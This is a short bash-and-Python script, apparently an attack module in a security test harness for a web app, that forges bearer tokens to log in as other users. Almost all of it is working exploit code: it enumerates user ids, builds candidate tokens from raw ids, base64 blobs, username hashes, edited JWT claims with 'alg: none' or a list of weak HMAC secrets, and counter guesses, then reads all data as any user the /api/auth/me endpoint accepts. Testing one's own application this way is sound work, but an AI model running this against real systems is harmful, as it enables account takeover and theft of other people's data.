#!/usr/bin/env bash
# ATTACK: log in as somebody else without their password by forging a bearer token.
# RULE:   a token proves who the caller is; it must be unguessable and impossible to rewrite.
# WHY IT MAY WORK: quick token schemes are weak: the user id or name itself, an unsigned
#         base64 blob, a JWT that accepts "alg: none" or is signed with a common secret, a hash
#         of the username, or a counter. Any of these lets a stranger become a victim.
# HOW:    look at our own token to learn the format, build candidates for the other users,
#         keep the ones /api/auth/me accepts as a different user, and read everything as them.
set -uo pipefail
cd "$(dirname "$0")"; . ./_lib.sh
attack <<'PY'
from _lib import *
import hashlib, hmac
t, me = outsider()
scout(t)
my_id, my_name = str(me.get("id")), str(me.get("username"))

def b64(b): return base64.urlsafe_b64encode(b).decode().rstrip("=")
def unb64(s):
    try: return base64.urlsafe_b64decode(s + "=" * (-len(s) % 4))
    except Exception: return b""

users = {}                                   # id -> username of everybody else
for i in sorted(KNOWN["users"]):
    if i == my_id: continue
    j = get(f"/api/users/{i}", t).json() or {}
    users[i] = str((j.get("user") or {}).get("username", ""))

cands = []
parts = t.split(".")
for uid, name in users.items():
    c = [uid, name, f"token-{uid}", f"token_{uid}", f"user-{uid}", f"user{uid}", f"{uid}:{name}",
         b64(name.encode()), b64(uid.encode()), hashlib.md5(name.encode()).hexdigest(),
         hashlib.sha1(name.encode()).hexdigest(), hashlib.sha256(name.encode()).hexdigest(),
         hashlib.sha256(uid.encode()).hexdigest()]
    if my_id in t: c.append(t.replace(my_id, uid))          # our id sits in the token unsigned
    if my_name in t: c.append(t.replace(my_name, name))     # or our name does
    raw = unb64(t)                                          # token is a base64 blob holding our id/name
    if raw and (my_id.encode() in raw or my_name.encode() in raw):
        c.append(b64(raw.replace(my_name.encode(), name.encode()).replace(my_id.encode(), uid.encode())))
    if len(parts) == 3:                                     # JWT: unsigned, or signed with a weak secret
        body = unb64(parts[1])
        try: claims = json.loads(body)
        except Exception: claims = {}
        for k, v in list(claims.items()):
            if str(v) == my_id: claims[k] = num(uid)
            if str(v) == my_name: claims[k] = name
        p = b64(json.dumps(claims).encode())
        c.append(b64(b'{"alg":"none","typ":"JWT"}') + "." + p + ".")
        for secret in ("secret", "changeme", "huddle", "dev", "password", "key", "jwt", "", "supersecret", "app"):
            sig = hmac.new(secret.encode(), (parts[0] + "." + p).encode(), hashlib.sha256).digest()
            c.append(parts[0] + "." + p + "." + b64(sig))
    cands += c
if t.isdigit():                                             # a counter: the tokens issued just before ours
    cands += [str(int(t) - k) for k in range(1, 40)]

seen = set()
for c in cands:
    if not alive(): break
    if not c or c in seen or c == t: continue
    seen.add(c)
    j = get("/api/auth/me", c).json() or {}
    who = str((j.get("user") or {}).get("id", "")) if isinstance(j, dict) else ""
    if who and who != my_id:
        read_all_as(c)
PY
